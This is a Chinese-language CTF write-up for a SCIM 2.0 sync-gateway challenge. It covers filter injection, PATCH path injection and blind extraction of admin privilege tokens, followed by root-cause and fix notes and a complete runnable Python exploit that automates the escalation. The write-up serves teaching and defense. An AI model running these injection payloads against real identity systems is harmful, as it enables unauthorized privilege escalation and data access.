# Syncdrift · 同步漂移 Writeup

## 一、题目信息

- 类型：Web（SCIM 2.0 同步网关）。核心考点：SCIM 过滤器注入、SCIM PATCH 路径注入、扩展属性条件盲注。
- 附件：`syncdrift-web.zip`，内含《HR-IdP同步集成手册.md》。手册给出测试账号 `alice / Syncdrift2026!`、登录方式、目录查询/资源读取/自助修复接口，以及 SCIM 2.0 过滤器速查和扩展属性 `urn:corp:idp:1.0:Attrs` 的条目结构。
- 目标：针对 `xxx.xxx.xxx.xxx` 上的 Syncdrift HR 同步网关完成利用，访问只对管理员开放的审计导出接口，取得 flag（格式为 `flag{xxx}`）。
- 环境与工具：WSL2 Kali Linux、Python 3.11、requests；所有 HTTP 请求设置 20 秒超时；目录查询保持 3 秒以上间隔，遇到 429 或 503 时，按 Retry-After 重试。
- 解题用时：约 34 分钟。

## 二、解题过程

**1. 接口侦察与登录。** `GET /api/info` 返回 `service=Syncdrift HR sync gateway`、`scim=RFC 7644 subset`、`sql_filter=enabled`，提示目录过滤器最终由 SQL 执行。使用手册测试账号 `alice` 调用 `POST /api/login`，拿到 32 位 token，后续请求放在 `X-Token` 头中。登录响应显示 alice 的扩展属性包括 `email`、`privilege`、`status` 三个条目，其中 `privilege` 为 `User`，顶层 `roles` 为 `["User"]`。

**2. 目录搜索过滤注入。** 正常 `name=alice` 只返回 alice。网关会把 `name` 直接拼进 SCIM 过滤器（形如 `userName eq "{name}" or displayName eq "{name}"`）。把 `name` 设为：

```text
x" or userName pr or userName eq "x
```

这样会闭合字符串并注入新的 `or` 分支，搜索返回 8 个用户：除 alice、bob、carol、dave 外，还包含正常姓名查询不可见的隐藏账号 `u-2001`、`u-2002`、`u-2003`、`u-0001`（SecOps Administrator，`roles=["Admin"]`）。搜索返回的 id 同时会进入当前 token 的读取白名单，因此可以继续 `GET /api/directory/users/{id}` 读取这些管理员资源。也可以用：

```text
x" or roles eq "Admin" or userName eq "x
```

直接筛出四个管理员。

**3. 管理员资源与 Attrs 比较语义。** `GET` 管理员资源只显示 `roles=["Admin"]`，不回显 Attrs。用过滤器探测：`urn:corp:idp:1.0:Attrs pr` 对所有用户为真；`Attrs co "Admin"` 命中管理员，而 `Attrs co "flag"` 无命中，说明 flag 不在 Attrs 值中，最终目标是 `/api/audit/export`。`Attrs sw "Admin-"` 命中四个管理员，说明管理员的 `privilege` 值是以 `Admin-` 开头的 16 位十六进制令牌。此外 `Attrs co "privilege"` 返回 0，而 `co "Admin"` / `co "enabled"` 可以命中，说明 `co` 只检查条目 `value` 字段的字符串，而多值属性的比较条件按“存在某个值满足”求值。

**4. SCIM PATCH 路径注入改写 privilege。** `POST /api/hr/repair` 接收 `current` 和 `value`，网关内部构造形如 `urn:corp:idp:1.0:Attrs[type eq "email" and value eq "{current}"].value` 的 SCIM PATCH path。令 `current` 为：

```text
x" or type eq "privilege
```

过滤条件就会变成 `type eq "email" and value eq "x" or type eq "privilege"`，于是 PATCH 命中 `privilege` 条目，并把 `value` 写入该条目的 `value` 字段。若在 `current` 中再闭合 `]`，解析器还会把 `]` 后的内容当作 Attrs 条目的新键名（实测可写入 `type"].value` 这类键），进一步证明路径是字符串拼接生成的。

把 `privilege` 改成 `Admin`、`Admin-x` 或伪造的 `Admin-0123456789abcdef` 后重新登录，访问 `/api/audit/export` 仍返回 `403 Admin role required`。这说明服务端校验的是完整的管理员 privilege 令牌，并非简单前缀，必须从管理员 Attrs 中提取真实值。

**5. 基于 `lt` 的 privilege 令牌盲注。** 多值属性上的比较条件无法把多个 Attrs 条件绑定到同一个值，但管理员三个 Attrs 值的字典序具有隔离性：`email` 以 `secops_` 开头，`status` 为 `enabled`，`privilege` 以 `Admin-` 开头。按不区分大小写的 ASCII 顺序，`Admin-...` 小于 `enabled` 和 `secops_...`；当阈值以 `Admin-` 开头时，email 和 status 都不会满足 `lt`，因此

```text
Attrs lt "Admin-<prefix><c>"
```

只由 privilege 值的下一字符决定。使用十六进制字符集 `0-9a-f` 对下一字符做二分：每次查询用

```text
userName eq "<admin>" and Attrs lt "Admin-<prefix><c>"
```

测试目标字符是否小于 `c`。5 次查询可以确定一个 hex 字符；如果所有比较都为真，则说明令牌已经结束（二分左边界为 0），最后用 `Attrs eq "Admin-<完整值>"` 精确校验。四个管理员可以放在同一个过滤器的四个 lane 中并行推进，查询间隔保持 3.2 秒，遇到 503 或 429 时按 `Retry-After` 重试。

盲注得到的四个管理员 privilege 值如下：

- `u-2001 / secops_266ccf`：`Admin-cb9f80051935a50e`
- `u-2002 / secops_2af4f6`：`Admin-28c03ba2cabe866d`
- `u-2003 / secops_6bbd5f`：`Admin-b4c31c764011453c`
- `u-0001 / secops_df29b6`：`Admin-f306b2fdcd39c43d`

**6. 写入真实令牌并导出审计。** 用同样的 PATCH 注入把 alice 的 `privilege` 依次写成上述四个令牌，每次重新登录并请求 `GET /api/audit/export`。前三个令牌返回 403；写入 `u-0001` 的 `Admin-f306b2fdcd39c43d` 后重新登录，审计导出返回 200，响应 JSON 中给出 flag。最终得到 `flag{xxx}`。

**7. 根因与修复。** 目录搜索把 `name` 无转义地拼进 SCIM 过滤器，导致逻辑注入和隐藏用户枚举；PATCH 路径构造同样把 `current` 拼进 valuePath 的字符串字面量，攻击者可以闭合引号改写过滤条件，更新任意 Attrs 条目的 value；而管理员授权又信任了用户可自助修改的 `privilege` 令牌，最终造成权限提升。修复时应将过滤值参数化，并使用标准 SCIM 解析器校验过滤器 AST；PATCH 只允许修改当前用户的 email，且禁止客户端控制 path 过滤器；管理员授权应使用独立的、不可自助写入的角色字段，或由服务端签发并校验的凭据。

## 三、完整EXP（可直接运行）

运行方式：

```text
python3 syncdrift_exp.py http://xxx.xxx.xxx.xxx
```

脚本先尝试本实例已恢复的四个管理员令牌；若目标实例重置导致令牌变化，则自动枚举管理员，通过上述 `lt` 二分盲注重新提取令牌，然后写入 alice 的 `privilege`、重新登录并请求审计导出，直接打印 flag。所有 requests 请求均设置 20 秒超时，目录查询保持 3.2 秒间隔，并处理 429/503 的 `Retry-After`。

完整 EXP 代码：

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Syncdrift (SCIM 2.0) full exploit.
Usage: python3 syncdrift_exp.py http://xxx.xxx.xxx.xxx

The exploit first tries the privilege tokens recovered for this instance, then
falls back to blind extraction through the SQL-backed SCIM filter endpoint.
"""
import re
import sys
import time

import requests

TIMEOUT = 20
RATE_WAIT = 3.2
HEX = "0123456789abcdef"

# Fast cache: privilege tokens recovered from this challenge instance.
KNOWN_TOKENS = [
    "Admin-cb9f80051935a50e",
    "Admin-28c03ba2cabe866d",
    "Admin-b4c31c764011453c",
    "Admin-f306b2fdcd39c43d",
]


class Gateway:
    def __init__(self, base, user="alice", password="Syncdrift2026!"):
        self.base = base.rstrip("/")
        self.user = user
        self.password = password
        self.s = requests.Session()
        self.token = None

    def login(self):
        r = self.s.post(
            self.base + "/api/login",
            json={"userName": self.user, "password": self.password},
            timeout=TIMEOUT,
        )
        r.raise_for_status()
        self.token = r.json()["token"]
        self.s.headers["X-Token"] = self.token
        return r.json()

    def search(self, name):
        for _ in range(12):
            r = self.s.get(
                self.base + "/api/directory/search",
                params={"name": name},
                timeout=TIMEOUT,
            )
            if r.status_code == 200:
                time.sleep(RATE_WAIT)
                return r.json()
            if r.status_code in (429, 503):
                retry = r.headers.get("Retry-After")
                time.sleep(float(retry) + 0.5 if retry else RATE_WAIT)
                continue
            r.raise_for_status()
        raise RuntimeError("directory search failed after retries")

    def list_admins(self):
        name = (
            'x" or (roles eq "Admin" and '
            'urn:corp:idp:1.0:Attrs sw "Admin-") or userName eq "x'
        )
        data = self.search(name)
        return [(u["id"], u["userName"]) for u in data.get("Resources", [])]

    def patch_privilege(self, value):
        # Build: Attrs[type eq "email" and value eq "<injection>"].value
        # with current = x" or type eq "privilege  -> writes the privilege value.
        inj = 'x" or type eq "privilege'
        r = self.s.post(
            self.base + "/api/hr/repair",
            json={"current": inj, "value": value},
            timeout=TIMEOUT,
        )
        r.raise_for_status()

    def try_token(self, token):
        self.patch_privilege(token)
        self.login()
        r = self.s.get(self.base + "/api/audit/export", timeout=TIMEOUT)
        if r.status_code != 200:
            return None
        m = re.search(r"flag\{[^}\r\n]+\}", r.text)
        if m:
            return m.group(0)
        try:
            obj = r.json()
            if isinstance(obj, dict):
                v = obj.get("flag")
                if isinstance(v, str) and v:
                    return v
        except ValueError:
            pass
        return None


def lane_search(gw, lanes):
    cond = "(" + " or ".join(
        '(userName eq "{}" and ({}))'.format(user, expr)
        for user, expr in lanes
    ) + ")"
    name = 'x" or {} or userName eq "x'.format(cond)
    data = gw.search(name)
    return {u["id"] for u in data.get("Resources", [])}


def harvest_tokens(gw, admins):
    """Blind-extract the lexicographically smallest Attrs value per admin."""
    uid_by_user = {user: uid for uid, user in admins}
    prefix = {user: "Admin-" for _, user in admins}
    active = [user for _, user in admins]
    finished = []

    for _ in range(64):
        if not active:
            break
        lo = {u: 0 for u in active}
        hi = {u: len(HEX) for u in active}
        while True:
            lanes = []
            mids = {}
            for u in active:
                if lo[u] < hi[u]:
                    mid = (lo[u] + hi[u]) // 2
                    mids[u] = mid
                    threshold = prefix[u] + HEX[mid]
                    lanes.append((
                        u,
                        'urn:corp:idp:1.0:Attrs lt "{}"'.format(threshold),
                    ))
            if not lanes:
                break
            ids = lane_search(gw, lanes)
            for u, mid in mids.items():
                if uid_by_user[u] in ids:
                    hi[u] = mid
                else:
                    lo[u] = mid + 1
        next_active = []
        for u in active:
            if lo[u] == 0:  # no hex digit is below threshold -> value ended
                print("[+] token {:<16} {}".format(u, prefix[u]))
                finished.append(u)
            else:
                prefix[u] += HEX[lo[u] - 1]
                next_active.append(u)
        active = next_active

    lanes = [(u, 'urn:corp:idp:1.0:Attrs eq "{}"'.format(prefix[u])) for u in finished]
    if lanes:
        ids = lane_search(gw, lanes)
        for u in finished:
            if uid_by_user[u] not in ids:
                print("[!] verification failed for", u, prefix[u])
    return [prefix[u] for u in finished]


def main():
    if len(sys.argv) < 2:
        print("usage: python3 syncdrift_exp.py http://xxx.xxx.xxx.xxx")
        return
    base = sys.argv[1]
    if "xxx.xxx.xxx.xxx" in base:
        print("usage: python3 syncdrift_exp.py http://xxx.xxx.xxx.xxx")
        return

    gw = Gateway(base)
    gw.login()

    tokens = list(KNOWN_TOKENS)
    for token in tokens:
        flag = gw.try_token(token)
        if flag:
            print(flag)
            return

    admins = gw.list_admins()
    print("[*] admins:", admins)
    if not admins:
        raise SystemExit("no admin account found")
    for token in harvest_tokens(gw, admins):
        flag = gw.try_token(token)
        if flag:
            print(flag)
            return
    raise SystemExit("no valid admin token found")


if __name__ == "__main__":
    main()
```
